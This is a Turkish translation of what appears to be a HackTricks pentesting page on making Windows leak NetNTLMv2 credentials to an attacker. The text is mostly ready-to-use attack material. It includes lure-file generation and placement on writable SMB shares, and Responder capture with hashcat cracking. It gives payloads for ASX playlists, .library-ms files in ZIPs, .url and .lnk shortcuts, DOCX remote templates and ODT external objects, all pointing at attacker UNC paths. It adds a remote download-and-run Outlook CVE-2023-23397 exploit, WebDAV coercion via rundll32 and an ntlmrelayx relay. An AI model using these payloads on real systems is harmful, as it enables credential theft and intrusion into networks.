# <span class="translation-source-anchor" id="places-to-steal-ntlm-creds"></span>NTLM kimlik bilgilerini ele geçirme yolları

{{#include ../../banners/hacktricks-training.md}}

**[https://osandamalith.com/2017/03/24/places-of-interest-in-stealing-netntlm-hashes/](https://osandamalith.com/2017/03/24/places-of-interest-in-stealing-netntlm-hashes/) adresinden çevrimiçi bir Microsoft Word dosyası indirmeye kadar tüm harika fikirleri inceleyin; NTLM sızıntıları kaynağı: https://github.com/soufianetahiri/TeamsNTLMLeak/blob/main/README.md ve [https://github.com/p0dalirius/windows-coerced-authentication-methods](https://github.com/p0dalirius/windows-coerced-authentication-methods)**<sup>[[12]](#references)[[13]](#references)[[14]](#references)</sup>

### <span class="translation-source-anchor" id="writable-smb-share--explorer-triggered-unc-lures-ntlm_theftscflnklibrary-msdesktopini"></span>Yazılabilir SMB paylaşımı + Explorer'ın tetiklediği UNC tuzakları (ntlm_theft/SCF/LNK/library-ms/desktop.ini)

Kullanıcıların veya zamanlanmış görevlerin Explorer'da göz attığı bir paylaşıma **yazabiliyorsanız**, meta verileri sizin UNC yolunuzu işaret eden dosyalar bırakın (ör. `\\ATTACKER\share`). Klasörün görüntülenmesi **örtük SMB kimlik doğrulamasını** tetikler ve dinleyicinize bir **NetNTLMv2** sızdırır.<sup>[[1]](#references)</sup>

1. **Tuzak dosyaları oluşturun** (SCF/URL/LNK/library-ms/desktop.ini/Office/RTF vb. biçimleri kapsar)

```bash
git clone https://github.com/Greenwolf/ntlm_theft && cd ntlm_theft
uv add --script ntlm_theft.py xlsxwriter
uv run ntlm_theft.py -g all -s <attacker_ip> -f lure
```

2. **Bunları yazılabilir paylaşıma bırakın** (kurbanın açacağı herhangi bir klasöre):

```bash
smbclient //victim/share -U 'guest%'
cd transfer\
prompt off
mput lure/*
```

3. **Dinleyin ve parolayı çözün**:

```bash
sudo responder -I <iface>          # capture NetNTLMv2
hashcat hashes.txt /opt/SecLists/Passwords/Leaked-Databases/rockyou.txt  # autodetects mode 5600
```

Windows aynı anda birden fazla dosyaya erişebilir; Explorer'ın önizlediği her şey (`BROWSE TO FOLDER`) hiçbir tıklama gerektirmez.

### <span class="translation-source-anchor" id="windows-media-player-playlists-asxwax"></span>Windows Media Player oynatma listeleri (.ASX/.WAX)

Hedefin sizin kontrolünüzdeki bir Windows Media Player oynatma listesini açmasını veya önizlemesini sağlayabilirseniz, girdiyi bir UNC yoluna yönlendirerek Net‑NTLMv2 sızdırabilirsiniz. WMP, başvurulan medyayı SMB üzerinden getirmeye çalışır ve örtük olarak kimlik doğrulaması yapar.<sup>[[3]](#references)[[4]](#references)</sup>

Örnek yük:

```xml
<asx version="3.0">
  <title>Leak</title>
  <entry>
    <title></title>
    <ref href="file://ATTACKER_IP\\share\\track.mp3" />
  </entry>
</asx>
```

Toplama ve parola çözme akışı:

```bash
# Capture the authentication
sudo Responder -I <iface>

# Crack the captured NetNTLMv2
hashcat hashes.txt /opt/SecLists/Passwords/Leaked-Databases/rockyou.txt
```

### <span class="translation-source-anchor" id="zip-embedded-library-ms-ntlm-leak-cve-2025-2407124055"></span>ZIP içine gömülü .library-ms NTLM sızıntısı (CVE-2025-24071/24055)

Windows Explorer, doğrudan bir ZIP arşivinin içinden açıldıklarında .library-ms dosyalarını güvenli olmayan biçimde işler. Kitaplık tanımı uzak bir UNC yolunu işaret ediyorsa (ör. \\attacker\share), ZIP içindeki .library-ms dosyasına göz atmak/onu başlatmak Explorer'ın UNC'yi listelemesine ve saldırgana NTLM kimlik doğrulama bilgilerini göndermesine neden olur. Böylece çevrimdışı olarak parolası çözülebilen veya olası bir aktarım saldırısında kullanılabilen bir NetNTLMv2 elde edilir.<sup>[[2]](#references)</sup>

Saldırganın UNC yolunu işaret eden temel bir .library-ms dosyası

```xml
<?xml version="1.0" encoding="UTF-8"?>
<libraryDescription xmlns="http://schemas.microsoft.com/windows/2009/library">
  <version>6</version>
  <name>Company Documents</name>
  <isLibraryPinned>false</isLibraryPinned>
  <iconReference>shell32.dll,-235</iconReference>
  <templateInfo>
    <folderType>{7d49d726-3c21-4f05-99aa-fdc2c9474656}</folderType>
  </templateInfo>
  <searchConnectorDescriptionList>
    <searchConnectorDescription>
      <simpleLocation>
        <url>\\10.10.14.2\share</url>
      </simpleLocation>
    </searchConnectorDescription>
  </searchConnectorDescriptionList>
</libraryDescription>
```

Uygulama adımları
- Yukarıdaki XML'i kullanarak .library-ms dosyasını oluşturun (IP adresinizi/ana makine adınızı ayarlayın).
- Dosyayı ZIP'leyin (Windows'ta: Gönder → Sıkıştırılmış (ziplenmiş) klasör) ve ZIP'i hedefe iletin.
- Bir NTLM yakalama dinleyicisi çalıştırın ve kurbanın ZIP'in içinden .library-ms dosyasını açmasını bekleyin.


### <span class="translation-source-anchor" id="outlook-calendar-reminder-sound-path-cve-2023-23397--zeroclick-netntlmv2-leak"></span>Outlook takvim hatırlatıcısı ses yolu (CVE-2023-23397) – sıfır tıklamayla Net‑NTLMv2 sızıntısı

Windows için Microsoft Outlook, takvim öğelerindeki genişletilmiş MAPI özelliği PidLidReminderFileParameter'ı işliyordu. Bu özellik bir UNC yolunu işaret ediyorsa (ör. \\attacker\share\alert.wav), hatırlatıcı çaldığında Outlook SMB paylaşımıyla bağlantı kurarak kullanıcı tıklama yapmadan kullanıcının Net‑NTLMv2 bilgisini sızdırırdı. Bu, 14 Mart 2023'te yamalandı; ancak eski/değiştirilmemiş sistem filoları ve geçmiş olay müdahalesi açısından hâlâ oldukça önemlidir.<sup>[[5]](#references)</sup>

PowerShell ile hızlı istismar (Outlook COM):

```powershell
# Run on a host with Outlook installed and a configured mailbox
IEX (iwr -UseBasicParsing https://raw.githubusercontent.com/api0cradle/CVE-2023-23397-POC-Powershell/main/CVE-2023-23397.ps1)
Send-CalendarNTLMLeak -recipient user@example.com -remotefilepath "\\10.10.14.2\share\alert.wav" -meetingsubject "Update" -meetingbody "Please accept"
# Variants supported by the PoC include \\host@80\file.wav and \\host@SSL@443\file.wav
```

Dinleyici tarafı:

```bash
sudo responder -I eth0  # or impacket-smbserver to observe connections
```

Notlar
- Hatırlatıcı tetiklendiğinde kurbanın yalnızca Outlook for Windows'u çalıştırıyor olması gerekir.
- Sızıntı, çevrimdışı parola kırma veya aktarma için uygun Net‑NTLMv2 sağlar (pass-the-hash değil).


### <span class="translation-source-anchor" id="lnkurl-icon-based-zeroclick-ntlm-leak-cve202550154--bypass-of-cve202524054"></span>.LNK/.URL simgeleri aracılığıyla sıfır tıklamalı NTLM sızıntısı (CVE‑2025‑50154 – CVE‑2025‑24054 atlatması)

Windows Gezgini, kısayol simgelerini otomatik olarak görüntüler. Son araştırmalar, Microsoft'un UNC simgeli kısayollar için Nisan 2025'te yayımladığı yamadan sonra bile kısayol hedefi bir UNC yolunda barındırılıp simge yerel tutulduğunda, hiç tıklama olmadan NTLM kimlik doğrulamasını tetiklemenin hâlâ mümkün olduğunu gösterdi (yama atlatmasına CVE‑2025‑50154 atandı). Klasörü görüntülemek bile Explorer'ın uzak hedeften meta verileri almasına ve saldırganın SMB sunucusuna NTLM göndermesine neden olur.<sup>[[6]](#references)</sup>

Minimal İnternet Kısayolu yükü (.url):

```ini
[InternetShortcut]
URL=http://intranet
IconFile=\\10.10.14.2\share\icon.ico
IconIndex=0
```

PowerShell ile Program Kısayolu yükü (.lnk):

```powershell
$lnk = "$env:USERPROFILE\Desktop\lab.lnk"
$w = New-Object -ComObject WScript.Shell
$sc = $w.CreateShortcut($lnk)
$sc.TargetPath = "\\10.10.14.2\share\payload.exe"  # remote UNC target
$sc.IconLocation = "C:\\Windows\\System32\\SHELL32.dll" # local icon to bypass UNC-icon checks
$sc.Save()
```

İletim fikirleri
- Kısayolu bir ZIP dosyasına koyup kurbanın dosyaya göz atmasını sağlayın.
- Kısayolu, kurbanın açacağı yazılabilir bir paylaşıma yerleştirin.
- Explorer'ın öğelere önizleme göstermesi için aynı klasöre başka yem dosyaları da koyun.

### <span class="translation-source-anchor" id="no-click-lnk-ntlm-leak-via-extradata-icon-path-cve202625185"></span>ExtraData simge yolu üzerinden sıfır tıklamalı .LNK NTLM sızıntısı (CVE‑2026‑25185)

Windows, `.lnk` meta verilerini yalnızca yürütme sırasında değil, **görüntüleme/önizleme** sırasında da (simge oluşturulurken) yükler. CVE‑2026‑25185, **ExtraData** bloklarının kabuğun bir simge yolunu çözümlemesine ve **yükleme sırasında** dosya sistemine erişmesine neden olduğu bir ayrıştırma yolunu ortaya koyuyor; yol uzaksa giden NTLM trafiği oluşuyor.

Temel tetikleme koşulları (`CShellLink::_LoadFromStream` içinde gözlemlenmiştir):
- ExtraData'ya **DARWIN_PROPS** (`0xa0000006`) ekleyin (simge güncelleme yordamını devreye sokar).
- **ICON_ENVIRONMENT_PROPS** (`0xa0000007`) ekleyin ve **TargetUnicode** alanını doldurun.
- Yükleyici, `TargetUnicode` içindeki ortam değişkenlerini genişletir ve elde edilen yolda `PathFileExistsW` işlevini çağırır.

`TargetUnicode` bir UNC yoluna çözümlenirse (ör. `\\attacker\share\icon.ico`), kısayolu içeren klasörü **yalnızca görüntülemek** bile giden kimlik doğrulamasını tetikler. Aynı yükleme yolu **dizin oluşturma** ve **antivirüs taraması** sırasında da tetiklenebilir; böylece pratik bir sıfır tıklamalı sızıntı yüzeyi oluşur.<sup>[[7]](#references)</sup>

Bu yapıları Windows grafik arayüzünü kullanmadan oluşturmak ve incelemek için **LnkMeMaybe** projesinde araştırma araçları (ayrıştırıcı/oluşturucu/arayüz) mevcuttur.<sup>[[8]](#references)</sup>


### <span class="translation-source-anchor" id="webdav-auth-coercion--credential-validation-via-davclntdlldavsetcookie"></span>`davclnt.dll,DavSetCookie` aracılığıyla WebDAV kimlik doğrulamasını zorlamak / kimlik bilgilerini doğrulamak

Yerel **WebDAV istemcisi** , geçerli oturum açma oturumunu istenen herhangi bir **HTTP/WebDAV** uç noktasına kimlik doğrulaması yapmaya zorlamak için kötüye kullanılabilir:

```cmd
rundll32.exe davclnt.dll,DavSetCookie <HOST> http://<TARGET>/C$/Windows
```

Bu neden kullanışlıdır:
- **Saldırganın kontrolündeki bir WebDAV sunucusuna** karşı, özel bir istemci yüklemeden **HTTP üzerinden NTLM** kimlik doğrulamasını tetikleyebilir.
- **Dahili ana bilgisayarlara** karşı, yanal hareket etmeden önce **çalınan kimlik bilgilerinin nerelerde kabul edildiğini doğrulamanın** sessiz bir yoludur.<sup>[[9]](#references)</sup>
- **SMB dış bağlantıları filtrelenmiş** ancak **HTTP/WebDAV** erişilebilir durumdaysa bu komut iyi bir alternatiftir.

İşleyişe ilişkin notlar:
- Kaynak ana bilgisayarda **WebClient** hizmeti çalışıyor olmalıdır.
- `rundll32.exe`, `davclnt.dll` dosyasını yükler ve WebDAV kimlik doğrulamasını **geçerli kullanıcının kimlik bilgilerini** kullanarak Windows'un gerçekleştirmesini sağlar.<sup>[[10]](#references)</sup>
- Kontrolünüzdeki altyapıya yönlendiriyorsanız şu tür NTLM destekli bir HTTP dinleyicisi/aktarıcısı kullanın:

```bash
# Capture or relay NTLM over HTTP/WebDAV
ntlmrelayx.py -t smb://<TARGET> --http-port 80
```

Tespit açısından bakıldığında, çok sayıda dahili sisteme karşı yinelenen `rundll32.exe davclnt.dll,DavSetCookie` çalıştırmaları, normal kullanıcı davranışından ziyade **kimlik bilgisi doğrulamasının / püskürtme benzeri yanal hareket hazırlığının** güçlü bir göstergesidir.<sup>[[9]](#references)[[11]](#references)</sup>

### <span class="translation-source-anchor" id="remote-notification-uris-for-webdav-ntlm-coercion"></span>WebDAV NTLM zorlaması için uzak bildirim URI'leri

Bir uygulama, uzaktan yapılandırılmış açılır pencere veya web görünümü adreslerini çözümlerse `file://` adresi, **belge açmaya veya yürütülebilir bir yük bırakmaya gerek kalmadan** dışarıya kimlik doğrulamayı zorlayabilir. AOMEI vakasında, tek piksellik bir bildirim uzak bir `DavWWWRoot` WebDAV yolunu gösteriyordu. Windows bu adrese tümleşik kimlik doğrulaması yapmaya çalıştı ve NetNTLMv2 sorgula-yanıtını açığa çıkardı. Tetikleyici, açılır pencerenin görünürlüğü değil URI'nin çözümlenmesiydi; yine de uygulamanın URI işleyicisine, [Windows WebClient davranışına](../../network-services-pentesting/pentesting-web/put-method-webdav.md#client-side-webdav-delivery-and-execution), ve dışarıya kimlik doğrulama ilkesine bağlıdır.<sup>[[16]](#references)</sup>

```ini
[PopWindow1]
Address="file://<ATTACKER_IP>/DavWWWRoot/campaign/24hour-flash-sale.html"
Width=1
Height=1
Priority=9999
```

Yukarıdaki komut tabanlı zorlama yönteminden farklı olarak bu giriş noktası, [yazılım bildirimi yapılandırmasının](../windows-local-privilege-escalation/abusing-auto-updaters-and-ipc.md#notification-configuration-as-a-second-update-trigger) denetimini gerektirir. Tek piksellik pencere ve yüksek öncelik, göze çarpmayan bir bildirimin bile istemcinin URI'yi çözümlemesini sağlayabileceğini gösterir.<sup>[[16]](#references)</sup>

### <span class="translation-source-anchor" id="office-remote-template-injection-docxdotm-to-coerce-ntlm"></span>NTLM'yi zorlamak için Office uzak şablon enjeksiyonu (.docx/.dotm)

Office belgeleri harici bir şablona başvurabilir. Ekli şablonu bir UNC yoluna ayarlarsanız belge açıldığında SMB üzerinden kimlik doğrulaması yapılır.

En az düzeyde DOCX ilişki değişikliği (word/ içinde):

1) word/settings.xml dosyasını düzenleyin ve ekli şablon başvurusunu ekleyin:

```xml
<w:attachedTemplate r:id="rId1337" xmlns:w="http://schemas.openxmlformats.org/wordprocessingml/2006/main" xmlns:r="http://schemas.openxmlformats.org/officeDocument/2006/relationships"/>
```

2) Edit word/_rels/settings.xml.rels dosyasını düzenleyin ve rId1337'ü UNC adresinize yönlendirin:

```xml
<Relationship Id="rId1337" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/attachedTemplate" Target="\\\\10.10.14.2\\share\\template.dotm" TargetMode="External" xmlns="http://schemas.openxmlformats.org/package/2006/relationships"/>
```

3) .docx biçiminde yeniden paketleyip teslim edin. SMB yakalama dinleyicinizi çalıştırın ve dosyanın açılmasını bekleyin.

### <span class="translation-source-anchor" id="odt-external-object-for-smb-authentication"></span>SMB kimlik doğrulaması için ODT harici nesnesi

Belge yükleme yolu `.odt` dosyalarını kabul ediyor ancak hedef sistem Office `.docx` dosyalarını açmıyorsa Office şablonu yerine bir OpenDocument harici nesnesi kullanın. Metasploit'in `auxiliary/fileformat/odt_badodt` modülü, `content.xml` dosyasında aşağıdaki gibi, yükleme sırasında kullanılan bir `draw:object` başvurusu içeren bir ODT oluşturur. `LHOST` değerini SMB dinleyicisine ayarlayın, ODT dosyasını izin verilen iş akışı üzerinden yükleyin ve bir kullanıcı ya da belge işleyicisi dosyayı açtığında giden NetNTLMv2 yanıtını yakalayın. Dosya adı uzantısı denetimi bu gömülü URL'yi incelemez; hedef sistemdeki gelen NTLM kısıtlamaları giden kimlik doğrulamasını mutlaka engellemez.<sup>[[15]](#references)</sup>

```xml
<draw:object xlink:href="file://<attacker-ip>/test.jpg" xlink:type="simple" xlink:show="embed" xlink:actuate="onLoad"/>
```

Yakalama sonrasında NTLM'yi aktarma veya kötüye kullanma fikirleri için şunlara göz atın:

{{#ref}}
README.md
{{#endref}}


## <span class="translation-source-anchor" id="references"></span>Kaynaklar
- [1] [HTB: Breach – Yazılabilir paylaşım tuzakları + Responder yakalaması → NetNTLMv2 kırma → Kerberoast svc_mssql](https://0xdf.gitlab.io/2026/02/10/htb-breach.html)
- [2] [HTB Fluffy – ZIP .library‑ms kimlik doğrulama sızıntısı (CVE‑2025‑24071/24055) → GenericWrite → DA için AD CS ESC16 (0xdf)](https://0xdf.gitlab.io/2025/09/20/htb-fluffy.html)
- [3] [HTB: Media — WMP NTLM sızıntısı → Web kök dizinine NTFS junction üzerinden RCE → FullPowers + GodPotato ile SYSTEM](https://0xdf.gitlab.io/2025/09/04/htb-media.html)
- [4] [Morphisec – 5 NTLM güvenlik açığı: Microsoft'ta yamalanmamış ayrıcalık yükseltme tehditleri](https://www.morphisec.com/blog/5-ntlm-vulnerabilities-unpatched-privilege-escalation-threats-in-microsoft/)
- [5] [MSRC – Microsoft, Outlook EoP'yi (CVE‑2023‑23397) azaltıyor ve PidLidReminderFileParameter aracılığıyla NTLM sızıntısını açıklıyor](https://www.microsoft.com/en-us/msrc/blog/2023/03/microsoft-mitigates-outlook-elevation-of-privilege-vulnerability/)
- [6] [Cymulate – Sıfır tıklama, tek NTLM: Microsoft güvenlik yaması atlatması (CVE‑2025‑50154)](https://cymulate.com/blog/zero-click-one-ntlm-microsoft-security-patch-bypass-cve-2025-50154/)
- [7] [TrustedSec – LnkMeMaybe: CVE‑2026‑25185 incelemesi](https://trustedsec.com/blog/lnkmemaybe-a-review-of-cve-2026-25185)
- [8] [TrustedSec LnkMeMaybe araçları](https://github.com/trustedsec/LnkMeMaybe)
- [9] [Rapid7 – BT Desteği Aradığında: Teams'ten etki alanının ele geçirilmesine uzanan ModeloRAT kampanyasının incelenmesi](https://www.rapid7.com/blog/post/tr-it-support-dissecting-modelorat-campaign-microsoft-teams-compromise)
- [10] [Microsoft Learn – davclnt.h başlığı](https://learn.microsoft.com/en-us/windows/win32/api/davclnt/)
- [11] [Splunk – Windows Rundll32 WebDAV İsteği](https://research.splunk.com/endpoint/320099b7-7eb1-4153-a2b4-decb53267de2/)
- [12] [osandamalith.com - Netntlm karmalarını çalmada ilgi çekici noktalar](https://osandamalith.com/2017/03/24/places-of-interest-in-stealing-netntlm-hashes)
- [13] [soufianetahiri/TeamsNTLMLeak](https://github.com/soufianetahiri/TeamsNTLMLeak/blob/main/README.md)
- [14] [p0dalirius/windows-coerced-authentication-methods](https://github.com/p0dalirius/windows-coerced-authentication-methods)
- [15] [HTB: Hercules — ODT harici nesnesiyle NTLM yakalama](https://0xdf.gitlab.io/2026/09/21/htb-hercules.html)
- [16] [Google Threat Intelligence Group ve Mandiant – Geçici tedarik zinciri kurcalamalarını araştırma](https://cloud.google.com/blog/topics/threat-intelligence/investigating-ephemeral-supply-chain-tampering)
